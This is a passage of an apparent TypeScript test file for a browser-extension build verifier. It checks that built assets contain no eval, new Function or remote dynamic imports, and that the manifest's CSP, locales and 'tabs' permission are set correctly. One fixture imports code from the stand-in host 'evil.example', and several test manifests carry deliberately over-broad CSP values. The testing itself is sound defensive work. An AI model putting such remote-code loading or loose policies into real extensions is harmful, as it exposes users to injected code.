      'const str = "eval(1) new Function() import(x)";',
      'export const loadApp = () => import("./App-1234abcd.js");',
      "export const loadStore = () => import('./store-5678ef90.js');",
    ].join('\n');
    assert.deepEqual(scanDistAssetJsForRemoteCode(cleanChunk, 'dist/assets/entry.js'), []);

    const badDynamicExpr = scanDistAssetJsForRemoteCode(
      'export function load(mod) { return import(mod); }',
      'dist/assets/bad.js',
    );
    assert.ok(badDynamicExpr.some((e: string) => e.includes('non-constant dynamic import')));

    const badTemplateExpr = scanDistAssetJsForRemoteCode(
      `export function load(name) { return import(\`./chunks/$\{name}.js\`); }`,
      'dist/assets/bad2.js',
    );
    assert.ok(badTemplateExpr.some((e: string) => e.includes('non-constant dynamic import')));

    const badRemoteImport = scanDistAssetJsForRemoteCode(
      'export const remote = () => import("https://evil.example/code.js");',
      'dist/assets/bad3.js',
    );
    assert.ok(badRemoteImport.some((e: string) => e.includes('remote dynamic import')));

    const badEvalAndFunc = scanDistAssetJsForRemoteCode(
      'const a = eval("1+1"); const b = new Function("return 2");',
      'dist/assets/bad4.js',
    );
    assert.ok(badEvalAndFunc.some((e: string) => e.includes('eval(')));
    assert.ok(badEvalAndFunc.some((e: string) => e.includes('new Function(')));

    // 2. Integration test on fixture: dist/assets/*.js dynamic import(), broad CSP, and missing _locales key
    const fixture = createTempExtensionFixture();
    try {
      fs.writeFileSync(
        path.join(fixture.distDir, 'assets', 'app.js'),
        'const load = (u) => import(u); console.log(load);\n',
        'utf8',
      );
      const dynRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(dynRes.ok, false);
      assert.ok(
        dynRes.errors.some(
          (e: string) => e.includes('dist/assets/app.js') && e.includes('dynamic import'),
        ),
      );

      // Restore clean app.js; test broad style-src `https:` and `frame-src https: http:` rejection
      fs.writeFileSync(
        path.join(fixture.distDir, 'assets', 'app.js'),
        'export const lazy = () => import("./shared.js");\n',
        'utf8',
      );
      const manifest = JSON.parse(
        fs.readFileSync(path.join(fixture.distDir, 'manifest.json'), 'utf8'),
      );
      manifest.content_security_policy.extension_pages =
        "default-src 'self'; script-src 'self'; worker-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'; img-src 'self' data: blob: https: http:; font-src 'self' data: https:; style-src 'self' 'unsafe-inline' https:; connect-src 'self' https: http:; frame-src https: http:";
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(manifest, null, 2),
        'utf8',
      );
      fs.writeFileSync(
        path.join(fixture.extDir, 'public', 'manifest.json'),
        JSON.stringify(manifest, null, 2),
        'utf8',
      );
      // Remove a referenced key from en locale to verify i18n check
      fs.writeFileSync(
        path.join(fixture.distDir, '_locales', 'en', 'messages.json'),
        JSON.stringify({ extName: { message: 'WebDesk' } }, null, 2),
        'utf8',
      );

      const cspAndLocaleBad = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(cspAndLocaleBad.ok, false);
      assert.ok(
        cspAndLocaleBad.errors.some((e: string) =>
          e.includes('"img-src" must include "chrome://extension-icon"'),
        ),
      );
      assert.ok(
        cspAndLocaleBad.errors.some(
          (e: string) => e.includes('"style-src"') && e.includes('"https:"'),
        ),
      );
      assert.ok(
        cspAndLocaleBad.errors.some(
          (e: string) => e.includes('"frame-src"') && e.includes('http:'),
        ),
      );
      assert.ok(cspAndLocaleBad.errors.some((e: string) => e.includes('__MSG_extDesc__')));

      // Overly broad `chrome:` in img-src must be rejected in favor of `chrome://extension-icon`
      const broadChromeManifest = JSON.parse(
        fs.readFileSync(path.join(fixture.distDir, 'manifest.json'), 'utf8'),
      );
      broadChromeManifest.content_security_policy.extension_pages = `default-src 'self'; script-src 'self'; worker-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'; img-src 'self' chrome: chrome://extension-icon data: blob: https: http:; font-src 'self' data: https:; style-src 'self' 'unsafe-inline' ${ALLOWED_STYLE_SRC_ORIGINS.join(' ')}; connect-src 'self' https: http:; frame-src https:`;
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(broadChromeManifest, null, 2),
        'utf8',
      );
      fs.writeFileSync(
        path.join(fixture.extDir, 'public', 'manifest.json'),
        JSON.stringify(broadChromeManifest, null, 2),
        'utf8',
      );
      const broadChromeRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(broadChromeRes.ok, false);
      assert.ok(
        broadChromeRes.errors.some((e: string) =>
          e.includes('must NOT allow overly broad "chrome:"'),
        ),
      );
    } finally {
      fixture.cleanup();
    }
  });

  it('strictly forbids resident "tabs" permission while requiring "tabs" in optional_permissions for Chrome and Firefox', () => {
    const fixture = createTempExtensionFixture();
    try {
      const baseManifest = JSON.parse(
        fs.readFileSync(path.join(fixture.extDir, 'public', 'manifest.json'), 'utf8'),
      );

      // 1. Resident "tabs" in permissions MUST be rejected
      const residentTabs = structuredClone(baseManifest);
      residentTabs.permissions = ['storage', 'contextMenus', 'activeTab', 'tabs'];
      fs.writeFileSync(
        path.join(fixture.extDir, 'public', 'manifest.json'),
        JSON.stringify(residentTabs, null, 2),
        'utf8',
      );
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(residentTabs, null, 2),
        'utf8',
      );
      const residentRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(residentRes.ok, false);
      assert.ok(
        residentRes.errors.some((e: string) =>
          e.includes('Permission "tabs" must be on-demand in optional_permissions'),
        ),
      );

      // 2. Missing "tabs" in optional_permissions MUST be rejected
      const missingOptTabs = structuredClone(baseManifest);
      missingOptTabs.optional_permissions = ['bookmarks', 'management'];
      fs.writeFileSync(
        path.join(fixture.extDir, 'public', 'manifest.json'),
        JSON.stringify(missingOptTabs, null, 2),
        'utf8',
      );
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(missingOptTabs, null, 2),
        'utf8',
      );
      const missingRes = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(missingRes.ok, false);
      assert.ok(
        missingRes.errors.some((e: string) =>
          e.includes('Expected "tabs" to be declared in optional_permissions'),
        ),
      );

      // 3. Restoring "tabs" strictly in optional_permissions passes both Chrome and Firefox audits
      fs.writeFileSync(
        path.join(fixture.extDir, 'public', 'manifest.json'),
        JSON.stringify(baseManifest, null, 2),
        'utf8',
      );
      fs.writeFileSync(
        path.join(fixture.distDir, 'manifest.json'),
        JSON.stringify(baseManifest, null, 2),
        'utf8',
      );
      const chromeOk = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(chromeOk.ok, true, `Chrome errors: ${JSON.stringify(chromeOk.errors)}`);

      buildFirefoxExtension({ extensionDir: fixture.extDir });
      const ffOk = verifyExtensionManifest({
        extensionDir: fixture.extDir,
        target: 'firefox',
        verifyDist: true,
        expectedOfficialServerUrl: DEFAULT_OFFICIAL_SERVER_URL,
      });
      assert.equal(ffOk.ok, true, `Firefox errors: ${JSON.stringify(ffOk.errors)}`);
    } finally {
      fixture.cleanup();
    }
  });
});
